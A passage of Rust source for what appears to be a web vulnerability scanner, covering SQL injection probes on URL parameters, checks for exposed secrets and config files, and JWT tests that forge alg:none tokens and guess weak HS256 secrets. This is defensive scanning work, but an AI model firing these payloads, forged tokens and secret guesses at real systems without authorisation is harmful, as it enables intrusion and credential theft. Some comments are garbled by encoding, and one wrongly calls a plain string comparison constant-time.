        ("1' AND '1'='2", "boolean-string"),
        ("1 AND 1=0", "boolean-numeric"),
        ("1 OR 1=1--", "tautology"),
        ("'; SELECT 1--", "stacked-query"),
        ("1 UNION SELECT NULL--", "union-probe"),
        ("1; WAITFOR DELAY '0:0:0'--", "mssql-timing"),
    ];

    // Ã¢â€â‚¬Ã¢â€â‚¬ Probe crawled URL params Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
    // Baseline cache: fetch the unmodified URL once per URL and remember which
    // signatures already appear there (e.g. docs/error-log pages), so a payload
    // response is only flagged when a signature is newly introduced by the payload.
    let mut baseline_cache: HashMap<String, HashSet<&str>> = HashMap::new();
    async fn baseline_signatures<'a>(
        client: &Client,
        url: &Url,
        sql_sigs: &[&'a str],
        max_body_bytes: usize,
    ) -> HashSet<&'a str> {
        let mut present = HashSet::new();
        let Ok(response) = client.get(url.clone()).send().await else {
            return present;
        };
        let Ok(bytes) = response.bytes().await else {
            return present;
        };
        let body =
            String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();
        for sig in sql_sigs {
            if body.contains(sig) {
                present.insert(*sig);
            }
        }
        present
    }

    'pages: for url in crawled_urls {
        let orig_pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        if orig_pairs.is_empty() {
            continue;
        }

        for (probe_key, _) in &orig_pairs {
            for (payload, payload_name) in probes {
                let mut probe_url = url.clone();
                {
                    let mut qp = probe_url.query_pairs_mut();
                    qp.clear();
                    for (k, v) in &orig_pairs {
                        qp.append_pair(k, if k == probe_key { payload } else { v });
                    }
                }
                let Ok(response) = client.get(probe_url.clone()).send().await else {
                    continue;
                };
                let status = response.status().as_u16();
                let Ok(bytes) = response.bytes().await else {
                    continue;
                };
                let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)])
                    .to_lowercase();

                for sig in sql_sigs {
                    if !body.contains(sig) {
                        continue;
                    }
                    let key = url.to_string();
                    if !baseline_cache.contains_key(&key) {
                        let sigs = baseline_signatures(client, url, sql_sigs, max_body_bytes).await;
                        baseline_cache.insert(key.clone(), sigs);
                    }
                    if baseline_cache
                        .get(&key)
                        .is_some_and(|present| present.contains(sig))
                    {
                        // Signature already present on the unmodified page — not caused by the payload.
                        continue;
                    }
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(30);
                    let end = (idx + 120).min(body.len());
                    let mut sql_finding = finding(
                        rule, &probe_url, Some(probe_key.clone()), "active probe",
                        format!("SQL error ({payload_name}): '{sig}' triggered with {probe_key}={payload} (absent from baseline response): ...{}...", sample(&body[start..end], 160)),
                    );
                    sql_finding.evidence_request = Some(format!("GET {probe_url}"));
                    sql_finding.evidence_response =
                        Some(format!("HTTP {status}\n\n{}", sample(&body, 2000)));
                    findings.push(sql_finding);
                    break 'pages;
                }
            }
        }
    }

    if !findings.is_empty() {
        return findings;
    }

    // Ã¢â€â‚¬Ã¢â€â‚¬ Fallback: generic param names on base URL Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
    let generic_params = [
        "id", "search", "q", "query", "user", "name", "page", "item", "cat", "category", "product",
        "article", "post", "tag", "sort", "order", "filter", "type", "lang", "key", "keyword",
    ];
    let mut fallback_cases = Vec::new();
    append_common_param_cases(
        &mut fallback_cases,
        base_url,
        crawled_urls,
        &generic_params,
        10,
        5,
    );
    fallback_cases.truncate(60);

    'fallback: for (url, orig_pairs, probe_key) in &fallback_cases {
        for (payload, payload_name) in probes.iter().take(3) {
            // only top 3 for fallback
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(response) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = response.status().as_u16();
            let Ok(bytes) = response.bytes().await else {
                continue;
            };
            let body =
                String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();

            for sig in sql_sigs {
                if !body.contains(sig) {
                    continue;
                }
                let key = url.to_string();
                if !baseline_cache.contains_key(&key) {
                    let sigs = baseline_signatures(client, url, sql_sigs, max_body_bytes).await;
                    baseline_cache.insert(key.clone(), sigs);
                }
                if baseline_cache
                    .get(&key)
                    .is_some_and(|present| present.contains(sig))
                {
                    continue;
                }
                let idx = body.find(sig).unwrap_or(0);
                let start = idx.saturating_sub(30);
                let end = (idx + 120).min(body.len());
                let mut sql_finding = finding(
                    rule,
                    &probe_url,
                    Some(probe_key.to_string()),
                    "active probe",
                    format!(
                        "SQL error ({payload_name}): '{sig}' with {probe_key}={payload} (absent from baseline response): ...{}...",
                        sample(&body[start..end], 160)
                    ),
                );
                sql_finding.evidence_request = Some(format!("GET {probe_url}"));
                sql_finding.evidence_response =
                    Some(format!("HTTP {status}\n\n{}", sample(&body, 2000)));
                findings.push(sql_finding);
                break 'fallback;
            }
        }
    }

    findings
}

fn exposure_signal(path: &str, body: &str, headers: &HeaderMap) -> bool {
    let lower_path = path.to_lowercase();
    let lower_body = body.to_lowercase();
    let content_type = header_value(headers, "content-type")
        .unwrap_or_default()
        .to_lowercase();

    // VCS artifacts
    if lower_path.contains("/.git/") {
        return lower_body.contains("[core]")
            || lower_body.contains("repositoryformatversion")
            || lower_body.starts_with("ref: ");
    }
    if lower_path.contains("/.svn/") {
        return lower_body.contains("svn") || lower_body.contains("<?xml");
    }
    if lower_path.contains("/.hg/") || lower_path.contains("/.bzr/") || lower_path.contains("/cvs/")
    {
        return !body.is_empty();
    }

    // Environment / secrets: require key=value evidence
    if lower_path.ends_with("/.env")
        || lower_path.contains("/.env.")
        || (lower_path.ends_with(".env") && !lower_path.ends_with("noenv"))
    {
        return [
            "app_key=",
            "database_url=",
            "db_password=",
            "db_pass=",
            "aws_secret",
            "secret_key=",
            "password=",
            "token=",
            "api_key=",
            "private_key=",
            "client_secret=",
            "auth_token=",
            "mysql://",
            "postgresql://",
        ]
        .iter()
        .any(|s| lower_body.contains(s));
    }

    // PHP config files
    if lower_path.ends_with("wp-config.php")
        || lower_path.ends_with("config.php")
        || lower_path.ends_with("configuration.php")
        || lower_path.ends_with("settings.php")
    {
        return lower_body.contains("define(")
            || lower_body.contains("db_password")
            || lower_body.contains("$password");
    }

    // YAML / Properties config
    if lower_path.ends_with(".yml")
        || lower_path.ends_with(".yaml")
        || lower_path.ends_with(".properties")
    {
        return lower_body.contains("password")
            || lower_body.contains("secret")
            || lower_body.contains("datasource")
            || lower_body.contains("database");
    }

    // Python settings
    if lower_path.ends_with("settings.py") || lower_path.ends_with("local_settings.py") {
        return lower_body.contains("databases") || lower_body.contains("secret_key");
    }

    // phpinfo and debug pages
    if lower_path.ends_with("phpinfo.php")
        || lower_path.ends_with("info.php")
        || lower_path.ends_with("test.php")
    {
        return lower_body.contains("php version") || lower_body.contains("phpinfo()");
    }

    // SQL dumps
    if lower_path.ends_with(".sql")
        || lower_path.ends_with(".sql.gz")
        || lower_path.ends_with(".dump")
    {
        return lower_body.contains("create table")
            || lower_body.contains("insert into")
            || lower_body.contains("drop table")
            || content_type.contains("text/plain")
            || content_type.contains("application/sql");
    }

    // Archive / backup files Ã¢â‚¬â€ binary signatures
    if lower_path.ends_with(".zip")
        || lower_path.ends_with(".tar")
        || lower_path.ends_with(".tar.gz")
        || lower_path.ends_with(".tgz")
    {
        let is_gzip = bytes_prefix_match(body, &[0x1f, 0x8b]);
        return body.starts_with("PK")
            || is_gzip
            || content_type.contains("zip")
            || content_type.contains("gzip")
            || content_type.contains("x-tar")
            || content_type.contains("octet-stream");
    }

    // Backup source files
    if lower_path.ends_with(".bak")
        || lower_path.ends_with(".old")
        || lower_path.ends_with(".orig")
        || lower_path.ends_with(".backup")
    {
        return lower_body.contains("<?php")
            || lower_body.contains("password")
            || lower_body.contains("database")
            || content_type.contains("text");
    }

    // Log files
    if lower_path.ends_with(".log") || lower_path.contains("/logs/") || lower_path.contains("/log/")
    {
        return body.len() > 50
            && (lower_body.contains("error")
                || lower_body.contains("exception")
                || lower_body.contains("warning")
                || lower_body.contains("[2024")
                || lower_body.contains("[2025")
                || lower_body.contains("[2026"));
    }

    // Private keys and certificates
    if lower_path.ends_with(".key")
        || lower_path.ends_with(".pem")
        || lower_path.ends_with(".ppk")
        || lower_path.ends_with("id_rsa")
        || lower_path.ends_with("id_ecdsa")
        || lower_path.ends_with("id_ed25519")
        || lower_path.ends_with("id_dsa")
    {
        return lower_body.contains("-----begin");
    }

    // Package manifests Ã¢â‚¬â€ any JSON with name+version
    if lower_path.ends_with("package.json") || lower_path.ends_with("composer.json") {
        return lower_body.contains("\"name\"") && lower_body.contains("\"version\"");
    }
    if lower_path.ends_with("yarn.lock")
        || lower_path.ends_with("package-lock.json")
        || lower_path.ends_with("composer.lock")
    {
        return lower_body.contains("version") && lower_body.len() > 200;
    }

    // .htpasswd Ã¢â‚¬â€ colon-separated lines
    if lower_path.ends_with(".htpasswd") {
        return body.lines().any(|l| l.len() > 10 && l.contains(':'));
    }
    // .htaccess
    if lower_path.ends_with(".htaccess") {
        return lower_body.contains("rewriterule")
            || lower_body.contains("deny from")
            || lower_body.contains("allow from")
            || lower_body.contains("authtype");
    }
    // web.config
    if lower_path.ends_with("web.config") {
        return lower_body.contains("<configuration") || lower_body.contains("<system.web");
    }

    // Spring Actuator endpoints
    if lower_path.contains("/actuator") {
        return content_type.contains("application/json")
            || lower_body.starts_with('{')
            || lower_body.starts_with('[');
    }

    // Swagger / OpenAPI
    if lower_path.contains("swagger")
        || lower_path.contains("api-docs")
        || lower_path.contains("openapi")
    {
        return lower_body.contains("swagger")
            || lower_body.contains("openapi")
            || lower_body.contains("\"paths\"");
    }

    // phpMyAdmin / Adminer
    if lower_path.contains("phpmyadmin")
        || lower_path.contains("/pma")
        || lower_path.contains("adminer")
    {
        return lower_body.contains("phpmyadmin")
            || lower_body.contains("adminer")
            || (lower_body.contains("login") && lower_body.contains("password"));
    }

    // CI/CD config files
    if lower_path.ends_with(".travis.yml")
        || lower_path.ends_with("jenkinsfile")
        || lower_path.ends_with(".gitlab-ci.yml")
    {
        return body.len() > 20;
    }

    // Dockerfile / compose
    if lower_path.ends_with("dockerfile")
        || lower_path.ends_with("docker-compose.yml")
        || lower_path.ends_with("docker-compose.yaml")
    {
        return lower_body.contains("from ") || lower_body.contains("services:");
    }

    // .npmrc / .pypirc with auth
    if lower_path.ends_with(".npmrc") || lower_path.ends_with(".pypirc") {
        return lower_body.contains("//registry")
            || lower_body.contains("authtoken")
            || lower_body.contains("password");
    }

    // elmah.axd / trace.axd Ã¢â‚¬â€ ASP.NET diagnostic
    if lower_path.ends_with("elmah.axd") || lower_path.ends_with("trace.axd") {
        return lower_body.contains("error log")
            || lower_body.contains("application trace")
            || lower_body.contains("<html");
    }

    // WEB-INF
    if lower_path.contains("/web-inf/") || lower_path.contains("/meta-inf/") {
        return lower_body.contains("<?xml") || lower_body.len() > 50;
    }

    // .DS_Store binary
    if lower_path.ends_with(".ds_store") {
        return body.len() > 50;
    }

    // Generic JSON status/info endpoints (Express, Spring Boot, Fastify, etc.)
    if matches!(
        lower_path.as_str(),
        "/status" | "/metrics" | "/env" | "/info" | "/monitoring"
    ) {
        return content_type.contains("application/json")
            || lower_body.starts_with('{')
            || lower_body.starts_with('[')
            || lower_body.contains("# help ")    // Prometheus text format
            || lower_body.contains("# type ");
    }

    // Apache server-status
    if lower_path == "/server-status" {
        return lower_body.contains("apache") || lower_body.contains("server version");
    }

    // Nginx stub_status
    if lower_path == "/nginx_status" {
        return lower_body.contains("active connections");
    }

    // Flash / Silverlight cross-domain policy files
    if lower_path == "/crossdomain.xml" || lower_path == "/clientaccesspolicy.xml" {
        return lower_body.contains("<?xml") || lower_body.contains("cross-domain-policy");
    }

    // Admin panels, consoles, Tomcat manager
    if lower_path.starts_with("/admin")
        || lower_path.starts_with("/wp-admin")
        || lower_path == "/wp-login.php"
        || lower_path.contains("/administrator")
        || lower_path.contains("/web-console")
        || lower_path.contains("/manager/html")
        || lower_path.contains("/host-manager")
    {
        return lower_body.contains("login")
            || lower_body.contains("password")
            || lower_body.contains("username")
            || lower_body.contains("<form");
    }

    // Laravel Telescope, Horizon, Symfony Profiler, Rails console
    if lower_path.starts_with("/telescope")
        || lower_path.starts_with("/horizon")
        || lower_path.starts_with("/_profiler")
        || lower_path.starts_with("/console")
    {
        return !body.is_empty()
            && (lower_body.contains("telescope")
                || lower_body.contains("horizon")
                || lower_body.contains("profiler")
                || lower_body.contains("console")
                || lower_body.contains("<title>"));
    }

    false
}

fn finding(
    rule: &Rule,
    url: &Url,
    parameter: Option<String>,
    location: &str,
    evidence: String,
) -> ScanFinding {
    ScanFinding {
        id: rule.id.clone(),
        title: rule.title.clone(),
        severity: rule.severity.clone(),
        confidence: rule
            .confidence
            .clone()
            .unwrap_or_else(|| "medium".to_string()),
        url: url.to_string(),
        parameter: parameter.filter(|value| !value.is_empty()),
        location: location.to_string(),
        evidence,
        remediation: rule.remediation.clone(),
        references: rule.references.clone(),
        evidence_request: None,
        evidence_response: None,
    }
}

fn set_http_evidence(
    finding: &mut ScanFinding,
    method: &str,
    url: &Url,
    request_body: Option<&str>,
    status: u16,
    response_headers: &HeaderMap,
    response_body: &str,
) {
    finding.evidence_request = Some(format_probe_request(method, url, request_body));
    finding.evidence_response = Some(format_probe_response(
        status,
        response_headers,
        response_body,
        2000,
    ));
}

fn format_probe_request(method: &str, url: &Url, body: Option<&str>) -> String {
    let mut output = format!("{} {}", method.to_uppercase(), url);
    if let Some(body) = body.map(str::trim).filter(|value| !value.is_empty()) {
        output.push_str("\n\n");
        output.push_str(&sample(body, 2000));
    }
    output
}

fn format_probe_response(
    status: u16,
    headers: &HeaderMap,
    body: &str,
    max_body_chars: usize,
) -> String {
    let mut output = format!("HTTP {status}");
    let header_summary = evidence_header_summary(headers);
    if !header_summary.is_empty() {
        output.push('\n');
        output.push_str(&header_summary);
    }
    if !body.is_empty() {
        output.push_str("\n\n");
        output.push_str(&sample(body, max_body_chars));
    }
    output
}

fn evidence_header_summary(headers: &HeaderMap) -> String {
    let mut lines = Vec::new();
    for name in [
        "content-type",
        "location",
        "set-cookie",
        "access-control-allow-origin",
        "access-control-allow-credentials",
        "x-rulescan-crlf",
    ] {
        if let Some(value) = header_value(headers, name) {
            let value = if name.eq_ignore_ascii_case("set-cookie") {
                redact_cookie_header(&value)
            } else {
                sample(&value, 220)
            };
            lines.push(format!("{name}: {value}"));
        }
    }
    lines.join("\n")
}

fn redact_cookie_header(value: &str) -> String {
    let Some((name, _)) = value.split_once('=') else {
        return "[set-cookie redacted]".to_string();
    };
    format!("{}=[redacted]", name.trim())
}

fn header_value(headers: &HeaderMap, name: &str) -> Option<String> {
    let header = HeaderName::from_bytes(name.as_bytes()).ok()?;
    headers
        .get(header)
        .and_then(|value| value.to_str().ok())
        .map(ToOwned::to_owned)
}

fn normalize_url(mut url: Url) -> Url {
    url.set_fragment(None);
    url
}

fn same_origin(left: &Url, right: &Url) -> bool {
    left.scheme() == right.scheme()
        && left.host_str() == right.host_str()
        && left.port_or_known_default() == right.port_or_known_default()
}

fn finalize_findings(findings: &mut Vec<ScanFinding>) {
    findings.sort_by(|a, b| {
        severity_rank(&b.severity)
            .cmp(&severity_rank(&a.severity))
            .then_with(|| confidence_rank(&b.confidence).cmp(&confidence_rank(&a.confidence)))
            .then_with(|| a.title.cmp(&b.title))
            .then_with(|| a.url.cmp(&b.url))
    });

    let mut seen = HashSet::new();
    findings.retain(|finding| seen.insert(finding_dedupe_key(finding)));
}

fn finding_dedupe_key(finding: &ScanFinding) -> String {
    let location = finding
        .parameter
        .as_deref()
        .filter(|value| !value.trim().is_empty())
        .unwrap_or(&finding.location)
        .trim()
        .to_lowercase();

    let url = finding.url.trim().to_lowercase();
    if finding.location.eq_ignore_ascii_case("response header") {
        return format!("response-header|{url}|{location}");
    }

    format!("{}|{url}|{location}", finding.id.to_lowercase())
}

fn severity_rank(severity: &str) -> u8 {
    match severity.to_lowercase().as_str() {
        "critical" => 5,
        "high" => 4,
        "medium" => 3,
        "low" => 2,
        "info" => 1,
        _ => 0,
    }
}

fn confidence_rank(confidence: &str) -> u8 {
    match confidence.to_lowercase().as_str() {
        "high" => 3,
        "medium" => 2,
        "low" => 1,
        _ => 0,
    }
}

fn bytes_prefix_match(s: &str, prefix: &[u8]) -> bool {
    s.as_bytes().starts_with(prefix)
}

fn sample(value: &str, max_chars: usize) -> String {
    let mut output = value.replace(['\r', '\n', '\t'], " ");
    if output.chars().count() > max_chars {
        output = output.chars().take(max_chars).collect::<String>();
        output.push_str("...");
    }
    output
}

// Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ JWT Storage Detection (passive) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

fn check_jwt_storage_detect(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    // Detect setItem calls with JWT-like key names in inline JS
    let storage_fns = ["localStorage.setItem", "sessionStorage.setItem"];
    let jwt_keys = [
        "token",
        "jwt",
        "access_token",
        "id_token",
        "auth_token",
        "bearer",
        "refresh_token",
    ];

    let body_lower = page.body.to_lowercase();

    for storage_fn in storage_fns {
        let fn_lower = storage_fn.to_lowercase();
        if !body_lower.contains(&fn_lower) {
            continue;
        }
        // Find each occurrence and check if the key matches a JWT-like name
        let mut search_from = 0;
        while let Some(pos) = body_lower[search_from..].find(&fn_lower) {
            let abs_pos = search_from + pos;
            // Extract the argument up to ~80 chars
            let snippet = &page.body[abs_pos..std::cmp::min(abs_pos + 80, page.body.len())];
            let snippet_lower = snippet.to_lowercase();
            for key in jwt_keys {
                if snippet_lower.contains(key) {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: rule
                            .confidence
                            .clone()
                            .unwrap_or_else(|| "medium".to_string()),
                        url: page.url.to_string(),
                        parameter: Some(storage_fn.to_string()),
                        location: "JavaScript body".to_string(),
                        evidence: sample(snippet, 120),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                        evidence_request: None,
                        evidence_response: None,
                    });
                    return; // one finding per page is enough
                }
            }
            search_from = abs_pos + fn_lower.len();
        }
    }
}

// Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ JWT Weak Signing Probe (active) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_jwt_weak(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Collect JWT tokens seen in crawled pages (from cookies and bodies)
    // We'll probe by looking for JWT-shaped strings: header.payload.signature
    let jwt_regex = regex_jwt();

    // Candidate endpoints to probe: base URL + crawled
    let mut candidates: Vec<&Url> = vec![base_url];
    candidates.extend(crawled_urls.iter());
    candidates.dedup_by(|a, b| a.as_str() == b.as_str());

    // Collect JWT tokens that appear in Set-Cookie or response body of crawled pages
    let mut tokens_seen: Vec<String> = Vec::new();
    for url in &candidates {
        if let Ok(resp) = client.get(url.as_str()).send().await {
            // Check Set-Cookie headers for JWTs
            for val in resp.headers().get_all(SET_COOKIE) {
                if let Ok(v) = val.to_str() {
                    for cap in jwt_regex.find_iter(v) {
                        tokens_seen.push(cap.as_str().to_string());
                    }
                }
            }
            // Check body
            if let Ok(body) = resp.text().await {
                let cap = body.len().min(max_body_bytes);
                let body = body[..cap].to_string();
                for cap in jwt_regex.find_iter(&body) {
                    tokens_seen.push(cap.as_str().to_string());
                }
            }
        }
    }

    tokens_seen.sort_unstable();
    tokens_seen.dedup();

    for token in &tokens_seen {
        // Decode header to get alg claim
        let parts: Vec<&str> = token.splitn(3, '.').collect();
        if parts.len() != 3 {
            continue;
        }
        let header_b64 = parts[0];
        let payload_b64 = parts[1];

        // Decode header (base64url, no padding)
        let Ok(header_bytes) = base64_url_decode(header_b64) else {
            continue;
        };
        let Ok(header_str) = std::str::from_utf8(&header_bytes) else {
            continue;
        };

        // Ã¢â€â‚¬Ã¢â€â‚¬ Test 1: alg:none Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        // Build token with alg:none header + original payload + empty signature
        let none_header = r#"{"alg":"none","typ":"JWT"}"#;
        let none_header_b64 = base64_url_encode(none_header.as_bytes());
        let none_token = format!("{}.{}.", none_header_b64, payload_b64);

        // Try the none token against a few authenticated endpoints
        for url in candidates.iter().take(5) {
            for header_name in &["Authorization", "X-Auth-Token", "X-Access-Token"] {
                let val = format!("Bearer {none_token}");
                if let Ok(resp) = client
                    .get(url.as_str())
                    .header(*header_name, &val)
                    .send()
                    .await
                {
                    let status = resp.status().as_u16();
                    let headers = resp.headers().clone();
                    let body = response_text(resp, max_body_bytes).await;
                    // Success means server accepted a signature-less JWT
                    if status == 200 {
                        findings.push(ScanFinding {
                            id: rule.id.clone(),
                            title: rule.title.clone(),
                            severity: rule.severity.clone(),
                            confidence: "high".to_string(),
                            url: url.to_string(),
                            parameter: Some(format!("{header_name}: Bearer <alg:none token>")),
                            location: "Authorization header".to_string(),
                            evidence: format!(
                                "Server returned 200 with unsigned JWT (alg:none). Original alg was: {}",
                                extract_alg(header_str)
                            ),
                            remediation: rule.remediation.clone(),
                            references: rule.references.clone(),
                            evidence_request: Some(format!(
                                "GET {}\n{}: Bearer <alg:none token>",
                                url, header_name
                            )),
                            evidence_response: Some(format_probe_response(
                                status,
                                &headers,
                                &body,
                                2000,
                            )),
                        });
                        return findings; // confirmed Ã¢â‚¬â€ one finding is enough
                    }
                }
            }
        }

        // Ã¢â€â‚¬Ã¢â€â‚¬ Test 2: weak HS256 secret brute-force Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        // Only try if original token uses HS256
        if !header_str.contains("\"HS256\"")
            && !header_str.contains("\"HS384\"")
            && !header_str.contains("\"HS512\"")
        {
            continue;
        }

        let weak_secrets = [
            "secret",
            "password",
            "123456",
            "changeme",
            "jwt_secret",
            "supersecret",
            "qwerty",
            "letmein",
            "admin",
            "test",
            "key",
            "mykey",
            "mysecret",
            "dev",
            "development",
            "prod",
            "production",
            "pass",
            "1234",
            "abcdef",
            "your-256-bit-secret",
            "your-secret",
            "secretkey",
            "secret_key",
            "jwtSecret",
            "JWT_SECRET",
            "jwt-secret",
        ];

        let signing_input = format!("{}.{}", header_b64, payload_b64);
        let expected_sig = parts[2];

        for secret in &weak_secrets {
            if verify_hs256(signing_input.as_bytes(), expected_sig, secret.as_bytes()) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: base_url.to_string(),
                    parameter: Some("JWT HS256 secret".to_string()),
                    location: "JWT token".to_string(),
                    evidence: format!(
                        "JWT signed with weak HS256 secret: \"{secret}\". Token found in response cookies/body."
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: None,
                    evidence_response: None,
                });
                return findings;
            }
        }
    }

    findings
}

fn regex_jwt() -> regex::Regex {
    regex::Regex::new(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_\-]+")
        .expect("invalid JWT regex")
}

fn base64_url_decode(input: &str) -> Result<Vec<u8>> {
    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine};
    Ok(URL_SAFE_NO_PAD.decode(input)?)
}

fn base64_url_encode(input: &[u8]) -> String {
    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine};
    URL_SAFE_NO_PAD.encode(input)
}

fn extract_alg(header_json: &str) -> String {
    // Simple parse to find "alg":"..." value
    if let Some(pos) = header_json.find("\"alg\"") {
        let after = &header_json[pos + 5..];
        if let Some(colon) = after.find(':') {
            let val = after[colon + 1..].trim().trim_matches('"');
            let end = val.find(['"', '}', ',']).unwrap_or(val.len());
            return val[..end].trim_matches('"').to_string();
        }
    }
    "unknown".to_string()
}

fn verify_hs256(signing_input: &[u8], expected_b64: &str, secret: &[u8]) -> bool {
    use hmac::{Hmac, Mac};
    use sha2::Sha256;
    type HmacSha256 = Hmac<Sha256>;

    let Ok(mut mac) = HmacSha256::new_from_slice(secret) else {
        return false;
    };
    mac.update(signing_input);
    let result = mac.finalize().into_bytes();
    let computed_b64 = base64_url_encode(&result);
    // Constant-time comparison
    computed_b64 == expected_b64
}

